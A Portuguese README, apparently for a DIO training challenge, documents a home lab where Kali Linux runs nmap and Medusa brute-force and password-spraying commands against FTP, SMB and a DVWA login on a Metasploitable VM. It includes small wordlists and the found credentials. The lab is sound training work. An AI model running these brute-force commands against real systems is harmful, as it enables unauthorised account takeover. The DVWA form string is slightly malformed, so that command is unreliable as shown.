# Desafio-Medusa-e-Kali-Linux
Projeto prático feito para o desafio da DIO usando duas máquinas virtuais no VirtualBox para testar ataques de força bruta em serviços de rede e aplicação web.

## O que tem aqui

- `usuarios.txt` — lista de usuários usada nos testes.
- `senhas.txt` — lista de senhas usada nos testes.
- `/images` — prints dos comandos que rodei no terminal.

---

## Como montei o laboratório

Coloquei o **Kali Linux** e o **Metasploitable** no VirtualBox usando rede **Host-Only** para fazer o isolamento da maquina da minha rede e tambem com que facilite a conexao do kali com o metasploitable.

Antes de começar os ataques, rodei o Nmap para confirmar que as portas estavam abertas:

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.102
```

![Scan Nmap](images/nmap.png)

---

## Listas de usuários e senhas

- `usuarios.txt`: `admin`, `root`, `msfadmin`, `user123`, `teste`
- `senhas.txt`: `admin`,`123456`,`Welcome123`,`msfadmin`,`senha123`

---

## Primeiro Teste realizado

### 1. Força bruta no FTP

Com as portas abertas no Metasploitable, rodei o Medusa apontando para o módulo `ftp` usando as duas wordlist:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M ftp -t 6
```

Depois do teste ele achou o usuário `msfadmin` e a senha `msfadmin`. Depois fiz a confirmação pelo comando `ftp 192.168.56.102` e realmente entrou.

![Teste FTP](images/medusa_ftp.png)

---

### 2. Enumeração e Password Spraying no SMB

Aqui utilizando o Medusa com o módulo `smbnt` testando uma senha (`-p msfadmin`) contra a lista de (`usuarios.txt`) para ele descobrir qual o usuário correto:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -p msfadmin -M smbnt
```

Ele confirmou o acesso `msfadmin:msfadmin` no compartilhamento `ADMIN$`.

![Teste SMB](images/medusa_smbnt.png)

---

### 3. Força bruta na tela de login do Site DVWA

No teste web, usei o **DVWA** rodando no Metasploitable (`http://192.168.56`).

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^Login=Login' \
-m 'FAIL=Login failed' -t 6
```

O teste das 25 combinações de usuário e senha e encontrou 14 combinações de login para o site do dvwa.

![Teste DVWA](images/medusa_dvwa.png)

---
